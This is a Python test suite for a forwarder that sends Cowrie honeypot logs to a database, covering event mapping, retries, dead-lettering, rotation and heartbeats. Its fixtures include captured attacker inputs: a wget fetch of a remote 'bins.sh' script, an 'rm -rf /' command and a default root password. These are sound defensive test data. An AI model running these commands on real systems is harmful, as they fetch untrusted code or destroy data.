#!/usr/bin/env python3
"""Tests for the forwarder.

Two halves.

map_event is the contract between the sensor and the database: whatever it
drops is gone permanently, because Cowrie's log rotates and there is no second
copy. It had no tests until three event types turned out to have been silently
discarded for the life of the project.

The rest is the delivery machinery — offsets, retries, dead-lettering, log
rotation. That is what makes delivery at-least-once, and it had no tests at
all, which is how post_batch came to treat a 500 as retryable forever and
stalled ingestion for twelve hours on 2026-09-06.

Stdlib only, matching the forwarder itself.
"""
import http.server
import io
import json
import os
import tempfile
import threading
import unittest
import urllib.error
from unittest import mock

# forwarder.py reads its config at import time.
os.environ.setdefault("FWD_BASE_URL", "https://example.invalid")
os.environ.setdefault("FWD_TOKEN", "test-token")

import forwarder  # noqa: E402


class TestMapEvent(unittest.TestCase):
    def test_login_failed_carries_the_credentials(self):
        kind, row = forwarder.map_event({
            "eventid": "cowrie.login.failed", "timestamp": "2026-08-16T10:00:00.000Z",
            "src_ip": "1.2.3.4", "session": "s1", "username": "root", "password": "xc3511",
        })
        self.assertEqual(kind, "event")
        self.assertEqual((row["username"], row["password"]), ("root", "xc3511"))
        self.assertNotIn("kind", row)

    def test_command_input_is_mapped_from_input_not_command(self):
        kind, row = forwarder.map_event({
            "eventid": "cowrie.command.input", "timestamp": "2026-08-16T10:00:00.000Z",
            "src_ip": "1.2.3.4", "session": "s1", "input": "wget http://1.2.3.4/bins.sh",
        })
        self.assertEqual(kind, "event")
        self.assertEqual(row["command"], "wget http://1.2.3.4/bins.sh")

    def test_file_download_uses_shasum(self):
        kind, row = forwarder.map_event({
            "eventid": "cowrie.session.file_download", "timestamp": "2026-08-16T10:00:00.000Z",
            "shasum": "a" * 64, "size": 4096, "destfile": "/tmp/bins.sh",
        })
        self.assertEqual(kind, "file")
        self.assertEqual(row["sha256"], "a" * 64)

    # --- the three that were being discarded --------------------------------

    def test_client_version_is_captured(self):
        kind, row = forwarder.map_event({
            "eventid": "cowrie.client.version", "timestamp": "2026-08-16T10:00:00.000Z",
            "src_ip": "1.2.3.4", "session": "s1", "version": "SSH-2.0-libssh2_1.9.0",
        })
        self.assertEqual(kind, "event")
        self.assertEqual(row["kind"], "client")
        self.assertEqual(row["client_version"], "SSH-2.0-libssh2_1.9.0")
        self.assertEqual(row["session_id"], "s1")

    def test_client_kex_captures_the_hassh(self):
        kind, row = forwarder.map_event({
            "eventid": "cowrie.client.kex", "timestamp": "2026-08-16T10:00:00.000Z",
            "src_ip": "1.2.3.4", "session": "s1",
            "hassh": "06046964c022c6407d15a27b12a6a4fb",
            "kexAlgs": ["curve25519-sha256"],
        })
        self.assertEqual(row["kind"], "client")
        self.assertEqual(row["hassh"], "06046964c022c6407d15a27b12a6a4fb")

    def test_version_and_kex_share_a_session_so_they_can_be_merged(self):
        _, a = forwarder.map_event({
            "eventid": "cowrie.client.version", "session": "s1", "src_ip": "1.2.3.4",
            "timestamp": "2026-08-16T10:00:00.000Z", "version": "SSH-2.0-Go"})
        _, b = forwarder.map_event({
            "eventid": "cowrie.client.kex", "session": "s1", "src_ip": "1.2.3.4",
            "timestamp": "2026-08-16T10:00:01.000Z", "hassh": "deadbeef"})
        self.assertEqual(a["session_id"], b["session_id"])
        self.assertEqual(a["kind"], b["kind"])

    def test_direct_tcpip_request_becomes_a_tunnel(self):
        kind, row = forwarder.map_event({
            "eventid": "cowrie.direct-tcpip.request", "timestamp": "2026-08-16T10:00:00.000Z",
            "src_ip": "1.2.3.4", "session": "s1", "dst_ip": "smtp.example.com", "dst_port": 25,
        })
        self.assertEqual(kind, "event")
        self.assertEqual(row["kind"], "tunnel")
        self.assertEqual((row["dst_host"], row["dst_port"]), ("smtp.example.com", 25))

    def test_direct_tcpip_data_is_ignored(self):
        # One event per relayed chunk. Forwarding these would flood the batcher
        # for no analytic gain; the request already records the destination.
        self.assertEqual(
            forwarder.map_event({"eventid": "cowrie.direct-tcpip.data", "session": "s1",
                                 "timestamp": "2026-08-16T10:00:00.000Z", "data": "x" * 500}),
            (None, None))

    def test_tunnel_without_a_destination_is_dropped(self):
        self.assertEqual(
            forwarder.map_event({"eventid": "cowrie.direct-tcpip.request", "session": "s1",
                                 "timestamp": "2026-08-16T10:00:00.000Z"}),
            (None, None))

    # --- robustness ---------------------------------------------------------

    def test_a_line_with_no_eventid_does_not_raise(self):
        # map_event is called from the tail loop without a try, so an
        # AttributeError here would kill ingestion until someone noticed.
        self.assertEqual(forwarder.map_event({"timestamp": "2026-08-16T10:00:00.000Z"}),
                         (None, None))
        self.assertEqual(forwarder.map_event({"eventid": None}), (None, None))

    def test_an_unhandled_event_type_is_ignored(self):
        self.assertEqual(
            forwarder.map_event({"eventid": "cowrie.log.closed", "session": "s1"}),
            (None, None))

    def test_new_kinds_are_tagged_and_old_ones_are_not(self):
        # The backend routes on `kind`; an untagged row goes to cowrie_events.
        # If a plain event ever gained a `kind`, it would silently stop being
        # counted in the event total the whole dashboard is built on.
        for eid in ("cowrie.login.failed", "cowrie.command.input", "cowrie.session.connect"):
            _, row = forwarder.map_event({
                "eventid": eid, "timestamp": "2026-08-16T10:00:00.000Z",
                "src_ip": "1.2.3.4", "session": "s1", "input": "x"})
            self.assertNotIn("kind", row, f"{eid} must stay an untagged event")


if __name__ == "__main__":
    unittest.main()


def http_error(code, body=b"nope"):
    """An HTTPError shaped the way urllib raises them, with a readable body."""
    return urllib.error.HTTPError("https://example.invalid", code, "err", {}, io.BytesIO(body))


class FakeResponse:
    """urlopen's context-manager response, with just the attribute we read."""

    def __init__(self, status):
        self.status = status

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False


class StateFileTests(unittest.TestCase):
    """The offset is the only thing standing between a restart and either
    replaying the whole log or skipping past unread events."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        patcher = mock.patch.object(forwarder, "STATE_PATH", os.path.join(self.tmp.name, "state.json"))
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_missing_state_starts_from_the_beginning(self):
        self.assertEqual(forwarder.load_state(), {"inode": None, "offset": 0})

    def test_corrupt_state_starts_over_rather_than_crashing(self):
        # A truncated write (power cut mid-save) must not wedge the service in
        # a crash loop. Starting over re-sends events, which is fine: delivery
        # is at-least-once by design.
        with open(forwarder.STATE_PATH, "w") as f:
            f.write("{not json")
        self.assertEqual(forwarder.load_state(), {"inode": None, "offset": 0})

    def test_state_round_trips(self):
        forwarder.save_state({"inode": 42, "offset": 1234})
        self.assertEqual(forwarder.load_state(), {"inode": 42, "offset": 1234})

    def test_save_is_atomic_and_leaves_no_temp_file(self):
        # Written to .tmp then os.replace'd, so a reader never sees a partial
        # file and a crash mid-write cannot corrupt the real one.
        forwarder.save_state({"inode": 1, "offset": 1})
        self.assertEqual(os.listdir(os.path.dirname(forwarder.STATE_PATH)), ["state.json"])

    def test_save_creates_the_state_directory(self):
        nested = os.path.join(self.tmp.name, "does", "not", "exist", "state.json")
        with mock.patch.object(forwarder, "STATE_PATH", nested):
            forwarder.save_state({"inode": 7, "offset": 7})
            self.assertTrue(os.path.exists(nested))


class PostBatchTests(unittest.TestCase):
    """Which HTTP statuses are permanent and which are worth retrying. Getting
    this wrong is not a subtle bug: park too much and honeypot data is thrown
    away, park too little and one poison batch stalls the pipeline forever."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        for name, value in (("STATE_PATH", os.path.join(self.tmp.name, "state.json")),):
            p = mock.patch.object(forwarder, name, value); p.start(); self.addCleanup(p.stop)
        # Backoff sleeps real seconds otherwise.
        p = mock.patch.object(forwarder.time, "sleep"); p.start(); self.addCleanup(p.stop)

    def deadletter_lines(self):
        path = os.path.join(self.tmp.name, "deadletter.jsonl")
        if not os.path.exists(path):
            return []
        with open(path) as f:
            return [json.loads(line) for line in f if line.strip()]

    def test_empty_batch_makes_no_request(self):
        with mock.patch.object(forwarder.urllib.request, "urlopen") as urlopen:
            forwarder.post_batch("https://x/events", "events", [])
        urlopen.assert_not_called()

    def test_success_returns_without_parking_anything(self):
        with mock.patch.object(forwarder.urllib.request, "urlopen", return_value=FakeResponse(200)):
            forwarder.post_batch("https://x/events", "events", [{"a": 1}])
        self.assertEqual(self.deadletter_lines(), [])

    def test_payload_rejections_are_parked_not_retried(self):
        # 400, 413 and 422 mean the backend will never accept this body. Retry
        # cannot help, so park it and move on.
        for code in (400, 413, 422):
            with self.subTest(code=code):
                with mock.patch.object(forwarder.urllib.request, "urlopen",
                                       side_effect=http_error(code)) as urlopen:
                    forwarder.post_batch("https://x/events", "events", [{"a": code}])
                self.assertEqual(urlopen.call_count, 1, "a permanent rejection must not be retried")
        parked = self.deadletter_lines()
        self.assertEqual([p["status"] for p in parked], [400, 413, 422])
        self.assertEqual(parked[0]["rows"], [{"a": 400}])

    def test_a_500_is_retried_and_never_parked(self):
        # The twelve-hour outage on 2026-09-06 was the other side of this: a
        # 500 retried the same poisoned batch every 60s forever. The retry is
        # correct — a 500 is the server's problem and may clear — so the fix
        # belonged in the backend, and this test pins the client behaviour so
        # nobody "fixes" it by discarding data instead.
        with mock.patch.object(forwarder.urllib.request, "urlopen",
                               side_effect=[http_error(500), FakeResponse(200)]) as urlopen:
            forwarder.post_batch("https://x/events", "events", [{"a": 1}])
        self.assertEqual(urlopen.call_count, 2)
        self.assertEqual(self.deadletter_lines(), [], "a 500 must never be dead-lettered")

    def test_auth_and_rate_limit_failures_are_retried_not_discarded(self):
        # A rotated or mistyped token is operator-fixable. Silently binning
        # captured attacks because of a config typo would be worse than
        # stalling visibly.
        for code in (401, 403, 408, 429):
            with self.subTest(code=code):
                with mock.patch.object(forwarder.urllib.request, "urlopen",
                                       side_effect=[http_error(code), FakeResponse(200)]) as urlopen:
                    forwarder.post_batch("https://x/events", "events", [{"a": 1}])
                self.assertEqual(urlopen.call_count, 2)
        self.assertEqual(self.deadletter_lines(), [])

    def test_network_errors_are_retried(self):
        with mock.patch.object(forwarder.urllib.request, "urlopen",
                               side_effect=[urllib.error.URLError("down"), FakeResponse(200)]) as urlopen:
            forwarder.post_batch("https://x/events", "events", [{"a": 1}])
        self.assertEqual(urlopen.call_count, 2)

    def test_socket_level_failures_are_retried_not_fatal(self):
        # A backend that accepts the connection and then stalls raises a bare
        # TimeoutError from the read, not a URLError. It used to escape the
        # retry loop and crash the forwarder, 28 times during the 2026-10-22
        # database outage.
        for exc in (TimeoutError("The read operation timed out"),
                    ConnectionResetError("reset"),
                    forwarder.http.client.RemoteDisconnected("closed")):
            with self.subTest(exc=type(exc).__name__):
                with mock.patch.object(forwarder.urllib.request, "urlopen",
                                       side_effect=[exc, FakeResponse(200)]) as urlopen:
                    forwarder.post_batch("https://x/events", "events", [{"a": 1}])
                self.assertEqual(urlopen.call_count, 2)
        self.assertEqual(self.deadletter_lines(), [])

    def test_request_carries_the_token_and_an_honest_user_agent(self):
        # Cloudflare's Browser Integrity Check 403s "Python-urllib/x.y" and
        # silently cut ingestion off on 2026-08-11. The header is load-bearing.
        captured = []
        def capture(req, **_kw):
            captured.append(req)
            return FakeResponse(200)

        with mock.patch.object(forwarder.urllib.request, "urlopen", side_effect=capture):
            forwarder.post_batch("https://x/events", "events", [{"a": 1}])
        req = captured[0]
        self.assertEqual(req.get_header("Authorization"), f"Bearer {forwarder.TOKEN}")
        self.assertEqual(req.get_header("User-agent"), "cowrie-forwarder/1.0")
        self.assertNotIn("python-urllib", req.get_header("User-agent").lower())
        self.assertEqual(json.loads(req.data), {"events": [{"a": 1}]})


class SizeCapTests(unittest.TestCase):
    """nginx 413s bodies over 1 MB. On 2026-11-13 forty ~97 KB commands in a
    row made eight batches of up to 4.3 MB, and every one of them was parked."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        p = mock.patch.object(forwarder, "STATE_PATH", os.path.join(self.tmp.name, "state.json"))
        p.start(); self.addCleanup(p.stop)
        p = mock.patch.object(forwarder.time, "sleep"); p.start(); self.addCleanup(p.stop)

    def big_rows(self, n):
        return [{"command": f"{i}:" + "x" * 97_000} for i in range(n)]

    def test_small_batches_are_left_whole(self):
        rows = [{"a": i} for i in range(100)]
        self.assertEqual(forwarder.split_by_size(rows), [rows])

    def test_every_chunk_fits_and_nothing_is_lost_or_reordered(self):
        rows = self.big_rows(40)
        chunks = forwarder.split_by_size(rows)
        self.assertGreater(len(chunks), 1)
        for chunk in chunks:
            self.assertLessEqual(len(json.dumps({"events": chunk}).encode()), forwarder.BATCH_BYTES + 16)
        self.assertEqual([r for c in chunks for r in c], rows)

    def test_a_row_bigger_than_the_cap_goes_alone(self):
        rows = [{"a": 1}, {"command": "x" * 2000}, {"a": 2}]
        self.assertEqual(forwarder.split_by_size(rows, limit=1000), [[rows[0]], [rows[1]], [rows[2]]])

    def test_an_oversized_batch_is_posted_in_pieces_under_nginx_limit(self):
        captured = []
        def capture(req, **_kw):
            captured.append(req.data)
            return FakeResponse(200)

        with mock.patch.object(forwarder.urllib.request, "urlopen", side_effect=capture):
            forwarder.post_batch("https://x/events", "events", self.big_rows(40))
        self.assertGreater(len(captured), 1)
        self.assertTrue(all(len(body) < 1024 * 1024 for body in captured))
        self.assertEqual(sum(len(json.loads(b)["events"]) for b in captured), 40)

    def test_a_rejected_piece_parks_only_its_own_rows(self):
        rows = self.big_rows(20)
        n = len(forwarder.split_by_size(rows))
        with mock.patch.object(forwarder.urllib.request, "urlopen",
                               side_effect=[http_error(422)] + [FakeResponse(200)] * (n - 1)):
            forwarder.post_batch("https://x/events", "events", rows)
        with open(os.path.join(self.tmp.name, "deadletter.jsonl")) as f:
            parked = [json.loads(line) for line in f]
        self.assertEqual(len(parked), 1)
        self.assertEqual(parked[0]["rows"], forwarder.split_by_size(rows)[0])

    def test_replay_re_splits_a_batch_parked_for_being_too_big(self):
        import replay_deadletter
        path = os.path.join(self.tmp.name, "deadletter.jsonl")
        with open(path, "w") as f:
            f.write(json.dumps({"ts": 1, "status": 413, "key": "events", "rows": self.big_rows(40)}) + "\n")
        sent = []
        def post(url, key, rows):
            sent.append(len(json.dumps({key: rows}).encode()))
            return True

        with mock.patch.object(replay_deadletter, "DL_PATH", path), \
             mock.patch.object(replay_deadletter, "post", side_effect=post), \
             mock.patch("builtins.print"):
            replay_deadletter.main()
        self.assertGreater(len(sent), 1)
        self.assertTrue(all(size < 1024 * 1024 for size in sent))
        self.assertFalse(os.path.exists(path))
        archives = [n for n in os.listdir(self.tmp.name) if n.startswith("deadletter.jsonl.done.")]
        self.assertEqual(len(archives), 1)

    def test_replay_never_overwrites_an_earlier_archive(self):
        import replay_deadletter
        path = os.path.join(self.tmp.name, "deadletter.jsonl")
        with open(path + ".done", "w") as f:
            f.write("earlier archive\n")
        with open(path, "w") as f:
            f.write(json.dumps({"ts": 1, "status": 413, "key": "events", "rows": [{"a": 1}]}) + "\n")

        with mock.patch.object(replay_deadletter, "DL_PATH", path), \
             mock.patch.object(replay_deadletter, "post", return_value=True), \
             mock.patch("builtins.print"):
            replay_deadletter.main()
        with open(path + ".done") as f:
            self.assertEqual(f.read(), "earlier archive\n")

    def test_replay_keeps_only_the_pieces_that_still_fail(self):
        import replay_deadletter
        path = os.path.join(self.tmp.name, "deadletter.jsonl")
        rows = self.big_rows(40)
        with open(path, "w") as f:
            f.write(json.dumps({"ts": 1, "status": 413, "key": "events", "rows": rows}) + "\n")
        calls = iter([False] + [True] * 100)

        with mock.patch.object(replay_deadletter, "DL_PATH", path), \
             mock.patch.object(replay_deadletter, "post", side_effect=lambda *_a: next(calls)), \
             mock.patch("builtins.print"):
            replay_deadletter.main()
        with open(path) as f:
            kept = [json.loads(line) for line in f]
        self.assertEqual(len(kept), 1)
        self.assertEqual(kept[0]["rows"], forwarder.split_by_size(rows)[0])
        self.assertEqual(kept[0]["status"], 413)


class DeadLetterTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        p = mock.patch.object(forwarder, "STATE_PATH", os.path.join(self.tmp.name, "state.json"))
        p.start(); self.addCleanup(p.stop)

    def test_parked_batches_append_rather_than_overwrite(self):
        forwarder.dead_letter("events", [{"a": 1}], 400)
        forwarder.dead_letter("files", [{"b": 2}], 413)
        with open(os.path.join(self.tmp.name, "deadletter.jsonl")) as f:
            lines = [json.loads(line) for line in f]
        self.assertEqual([x["key"] for x in lines], ["events", "files"])
        self.assertEqual(lines[1]["rows"], [{"b": 2}])

    def test_an_unwritable_dead_letter_file_does_not_kill_the_forwarder(self):
        # Losing one batch is bad. Crashing the service and losing every
        # subsequent batch is worse.
        with mock.patch.object(forwarder, "STATE_PATH", "/proc/nonexistent/state.json"):
            forwarder.dead_letter("events", [{"a": 1}], 400)  # must not raise


class TimestampTests(unittest.TestCase):
    """Cowrie labels local wall-clock times with 'Z'. Correcting that twice is
    as wrong as not correcting it at all."""

    def test_passthrough_when_correction_is_off(self):
        with mock.patch.object(forwarder, "COWRIE_TZ", "utc"):
            self.assertEqual(forwarder.normalize_ts("2026-07-01T12:00:00.000Z"),
                             "2026-07-01T12:00:00.000Z")

    def test_unrecognised_shapes_pass_through_unmangled(self):
        with mock.patch.object(forwarder, "COWRIE_TZ", "local"):
            for odd in ("", None, "not-a-timestamp", "2026-13-45T99:99:99Z"):
                self.assertEqual(forwarder.normalize_ts(odd), odd)

    def test_both_cowrie_timestamp_formats_parse(self):
        self.assertIsNotNone(forwarder._parse_naive("2026-07-01T12:00:00.123456Z"))
        self.assertIsNotNone(forwarder._parse_naive("2026-07-01T12:00:00"))
        self.assertIsNone(forwarder._parse_naive("01/07/2026"))

    def test_local_correction_produces_a_z_suffixed_utc_string(self):
        with mock.patch.object(forwarder, "COWRIE_TZ", "local"):
            out = forwarder.normalize_ts("2026-07-01T12:00:00.000Z")
        self.assertTrue(out.endswith("Z"), out)
        self.assertIsNotNone(forwarder._parse_naive(out))


class RotationTests(unittest.TestCase):
    """Cowrie renames cowrie.json to cowrie.json.DATE, keeping the inode. The
    unread tail of the old file is lost unless it is followed by inode."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.log = os.path.join(self.tmp.name, "cowrie.json")
        p = mock.patch.object(forwarder, "LOG_PATH", self.log); p.start(); self.addCleanup(p.stop)
        self.state = os.path.join(self.tmp.name, "state", "state.json")
        p = mock.patch.object(forwarder, "STATE_PATH", self.state); p.start(); self.addCleanup(p.stop)

    def write_rotated(self, date, *commands):
        path = f"{self.log}.{date}"
        with open(path, "w") as f:
            for c in commands:
                f.write(json.dumps({"eventid": "cowrie.command.input", "input": c, "session": "s1"}) + "\n")
        return path

    def test_finds_the_rotated_file_by_inode(self):
        rotated = self.log + ".2026-09-01"
        with open(rotated, "w") as f:
            f.write("{}\n")
        inode = os.stat(rotated).st_ino
        self.assertEqual(forwarder.find_rotated(inode), rotated)

    def test_returns_none_when_no_file_matches(self):
        self.assertIsNone(forwarder.find_rotated(999999999))

    def test_the_live_log_is_never_offered_as_its_own_rotation(self):
        with open(self.log, "w") as f:
            f.write("{}\n")
        self.assertIsNone(forwarder.find_rotated(os.stat(self.log).st_ino))

    def test_drain_forwards_only_what_is_past_the_offset(self):
        rotated = self.log + ".2026-09-01"
        first = json.dumps({"eventid": "cowrie.command.input", "input": "whoami", "session": "s1"}) + "\n"
        second = json.dumps({"eventid": "cowrie.command.input", "input": "uname -a", "session": "s1"}) + "\n"
        with open(rotated, "w") as f:
            f.write(first + second)
        with mock.patch.object(forwarder, "flush") as flush:
            forwarder.drain_rotated(rotated, len(first))
        events = flush.call_args[0][0]
        self.assertEqual([e["command"] for e in events], ["uname -a"])

    def test_a_final_line_without_a_newline_is_left_for_the_next_pass(self):
        # Cowrie may be mid-write. A line is only complete once its newline
        # lands, so an unterminated final line is skipped even when it happens
        # to parse — otherwise the reader consumes a prefix of a record and the
        # rest of it is never seen again.
        #
        # The line below is deliberately valid JSON. An earlier version of this
        # test used a truncated fragment, which `except ValueError` would have
        # skipped anyway, so it passed with the newline check deleted.
        rotated = self.log + ".2026-09-01"
        good = json.dumps({"eventid": "cowrie.command.input", "input": "id", "session": "s1"}) + "\n"
        unterminated = json.dumps({"eventid": "cowrie.command.input", "input": "rm -rf /", "session": "s1"})
        with open(rotated, "w") as f:
            f.write(good + unterminated)
        with mock.patch.object(forwarder, "flush") as flush:
            forwarder.drain_rotated(rotated, 0)
        self.assertEqual([e["command"] for e in flush.call_args[0][0]], ["id"])

    def test_malformed_json_is_skipped_not_fatal(self):
        rotated = self.log + ".2026-09-01"
        good = json.dumps({"eventid": "cowrie.command.input", "input": "id", "session": "s1"}) + "\n"
        with open(rotated, "w") as f:
            f.write("this is not json\n" + good)
        with mock.patch.object(forwarder, "flush") as flush:
            forwarder.drain_rotated(rotated, 0)
        self.assertEqual([e["command"] for e in flush.call_args[0][0]], ["id"])

    def test_an_unreadable_rotated_file_is_reported_not_raised(self):
        with mock.patch.object(forwarder, "flush") as flush:
            forwarder.drain_rotated(os.path.join(self.tmp.name, "gone.json"), 0)
        flush.assert_not_called()

    def test_a_post_timeout_while_draining_is_retried_not_treated_as_unreadable(self):
        # 2026-11-02: TimeoutError is an OSError, the drain's `except OSError`
        # caught it, logged "could not drain rotated cowrie.json.2026-10-30"
        # and the rest of that file was dropped. A slow backend must block the
        # drain, not end it.
        rotated = self.write_rotated("2026-10-30", "id")
        with mock.patch.object(forwarder.time, "sleep"), \
             mock.patch.object(forwarder.urllib.request, "urlopen",
                               side_effect=[TimeoutError("The read operation timed out"),
                                            FakeResponse(200)]) as urlopen:
            forwarder.drain_rotated(rotated, 0)
        self.assertEqual(urlopen.call_count, 2)
        self.assertEqual(forwarder.load_state(),
                         {"inode": os.stat(rotated).st_ino, "offset": os.path.getsize(rotated)})

    def test_drain_saves_progress_against_the_rotated_file(self):
        # A restart part-way through a drain must resume where it stopped, and
        # find_rotated can only locate the file again by its inode.
        rotated = self.write_rotated("2026-10-30", *[f"cmd{i}" for i in range(5)])
        with mock.patch.object(forwarder, "BATCH_MAX", 2), mock.patch.object(forwarder, "flush"):
            forwarder.drain_rotated(rotated, 0)
        state = forwarder.load_state()
        self.assertEqual(state["inode"], os.stat(rotated).st_ino)
        self.assertEqual(state["offset"], os.path.getsize(rotated))

    def test_catch_up_drains_every_file_rotated_since_the_saved_one(self):
        # An outage spanning several rotations: the saved offset points into
        # the 10-30 file, and 10-31 and 11-01 were rotated after it. Draining
        # only the 10-30 file skipped the days in between.
        older = self.write_rotated("2026-10-29", "already-sent")
        first = self.write_rotated("2026-10-30", "sent", "unsent")
        self.write_rotated("2026-10-31", "day2")
        self.write_rotated("2026-11-01", "day3a", "day3b")
        with open(self.log, "w") as f:
            f.write(json.dumps({"eventid": "cowrie.command.input", "input": "live", "session": "s1"}) + "\n")
        offset = len(open(first).readline())

        sent = []
        with mock.patch.object(forwarder, "flush",
                               side_effect=lambda ev, _f: sent.extend(e["command"] for e in ev)):
            forwarder.catch_up({"inode": os.stat(first).st_ino, "offset": offset})

        self.assertEqual(sent, ["unsent", "day2", "day3a", "day3b"])
        self.assertTrue(os.path.exists(older))

    def test_catch_up_with_the_saved_file_gone_sends_nothing(self):
        # Nothing to anchor on, so nothing can be replayed without risking a
        # duplicate of everything; it is reported instead.
        self.write_rotated("2026-10-31", "day2")
        with mock.patch.object(forwarder, "flush") as flush:
            forwarder.catch_up({"inode": 999999999, "offset": 10})
        flush.assert_not_called()


class HeartbeatTests(unittest.TestCase):
    """The heartbeat reports on delivery and must never touch it. Everything
    here is about what happens when the heartbeat itself goes wrong."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.log = os.path.join(self.tmp.name, "cowrie.json")
        self.state = os.path.join(self.tmp.name, "state.json")
        for name, value in (("LOG_PATH", self.log), ("STATE_PATH", self.state),
                            ("last_delivery", {"at": None})):
            p = mock.patch.object(forwarder, name, value); p.start(); self.addCleanup(p.stop)

    def write(self, path, size):
        with open(path, "w") as f:
            f.write("x" * size)
        return os.stat(path).st_ino

    def test_reads_this_machine(self):
        # /proc and a filesystem are all it needs, so it runs for real here.
        v = forwarder.vitals()
        self.assertGreater(v["uptime_seconds"], 0)
        self.assertTrue(0 < v["mem_used_percent"] < 100)
        self.assertTrue(0 < v["disk_used_percent"] <= 100)
        json.dumps(v)

    def test_a_probe_that_fails_is_left_out_and_the_rest_still_go(self):
        def broken():
            raise FileNotFoundError("/sys/class/thermal/thermal_zone0/temp")
        with mock.patch.dict(forwarder.PROBES, {"cpu_temp_c": broken, "load1": lambda: 0.5}):
            v = forwarder.vitals()
        self.assertNotIn("cpu_temp_c", v)
        self.assertEqual(v["load1"], 0.5)

    def test_backlog_is_the_log_past_the_saved_offset(self):
        ino = self.write(self.log, 1000)
        forwarder.save_state({"inode": ino, "offset": 400})
        self.assertEqual(forwarder.undelivered_bytes(), 600)

    def test_backlog_covers_every_file_rotated_during_an_outage(self):
        # The delivered day before the outage must not count; the rest of the
        # file the offset is in, the day after it and today must.
        self.write(self.log + ".2026-10-21", 5000)
        ino = self.write(self.log + ".2026-10-22", 1000)
        self.write(self.log + ".2026-10-23", 300)
        self.write(self.log, 70)
        forwarder.save_state({"inode": ino, "offset": 900})
        self.assertEqual(forwarder.undelivered_bytes(), 100 + 300 + 70)

    def test_parked_batches_are_counted_by_line(self):
        self.assertEqual(forwarder.parked_batches(), 0)
        for _ in range(3):
            forwarder.dead_letter("events", [{"command": "x" * 100_000}], 413)
        self.assertEqual(forwarder.parked_batches(), 3)

    def test_last_delivery_is_an_accepted_post_and_not_a_parked_one(self):
        self.assertIsNone(forwarder.last_delivery_at())
        with mock.patch.object(forwarder.urllib.request, "urlopen", side_effect=http_error(413)):
            forwarder.post_batch("https://x/events", "events", [{"a": 1}])
        self.assertIsNone(forwarder.last_delivery_at(), "dead-lettering is not delivery")
        with mock.patch.object(forwarder.urllib.request, "urlopen", return_value=FakeResponse(200)):
            forwarder.post_batch("https://x/events", "events", [{"a": 1}])
        self.assertRegex(forwarder.last_delivery_at(), r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")

    def test_every_failure_is_swallowed_after_one_attempt(self):
        # 404 is the forwarder reaching an API from before the endpoint.
        for exc in (http_error(404), http_error(401), http_error(500), urllib.error.URLError("down"),
                    TimeoutError("slow"), forwarder.http.client.BadStatusLine("?"), ValueError("odd")):
            with self.subTest(exc=repr(exc)):
                with mock.patch.object(forwarder.urllib.request, "urlopen", side_effect=exc) as urlopen:
                    self.assertFalse(forwarder.send_heartbeat())
                self.assertEqual(urlopen.call_count, 1)

    def test_it_is_sent_like_every_other_post_with_a_short_timeout(self):
        with mock.patch.object(forwarder.urllib.request, "urlopen",
                               return_value=FakeResponse(200)) as urlopen:
            self.assertTrue(forwarder.send_heartbeat())
        req = urlopen.call_args.args[0]
        self.assertTrue(req.full_url.endswith("/api/cowrie/heartbeat"))
        self.assertEqual(req.get_header("Authorization"), f"Bearer {forwarder.TOKEN}")
        # Without it Cloudflare answers 403, as it did on 2026-08-11.
        self.assertEqual(req.get_header("User-agent"), "cowrie-forwarder/1.0")
        self.assertLessEqual(urlopen.call_args.kwargs["timeout"], 5)

    def test_it_keeps_beating_while_delivery_is_stuck_retrying(self):
        # The case it exists for: the API answers, but every event batch gets a
        # 500, as on 2026-09-06, so post_chunk never returns. A real server and
        # real threads, because the point is that neither waits on the other.
        beats, posts = [], []
        three = threading.Event()

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                body = self.rfile.read(int(self.headers["Content-Length"]))
                beating = self.path.endswith("/heartbeat")
                (beats if beating else posts).append(json.loads(body))
                if len(beats) >= 3 and posts:
                    three.set()
                self.send_response(200 if beating or three.is_set() else 500)
                self.end_headers()

            def log_message(self, *_a):
                pass

        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{server.server_address[1]}"

        stop = threading.Event()
        self.addCleanup(stop.set)

        def nap(_secs):
            if stop.wait(0.01):
                raise SystemExit
        with mock.patch.object(forwarder, "HEARTBEAT_URL", base + "/heartbeat"), \
             mock.patch.object(forwarder.time, "sleep", nap), \
             mock.patch.object(forwarder.sys, "stderr", io.StringIO()):
            forwarder.start_heartbeat()
            forwarder.post_batch(base + "/events", "events", [{"a": 1}])
        self.assertGreaterEqual(len(beats), 3)
        self.assertGreaterEqual(len(posts), 2, "the batch was retried until it was accepted")
        self.assertIn("uptime_seconds", beats[0])

    def test_no_thread_means_no_heartbeat_and_nothing_else(self):
        no_threads = RuntimeError("can't start new thread")
        with mock.patch.object(forwarder.threading, "Thread", side_effect=no_threads), \
             mock.patch.object(forwarder.sys, "stderr", io.StringIO()):
            forwarder.start_heartbeat()

    def test_it_can_be_turned_off(self):
        with mock.patch.object(forwarder, "HEARTBEAT_SECS", 0), \
             mock.patch.object(forwarder.threading, "Thread") as thread:
            forwarder.start_heartbeat()
        thread.assert_not_called()
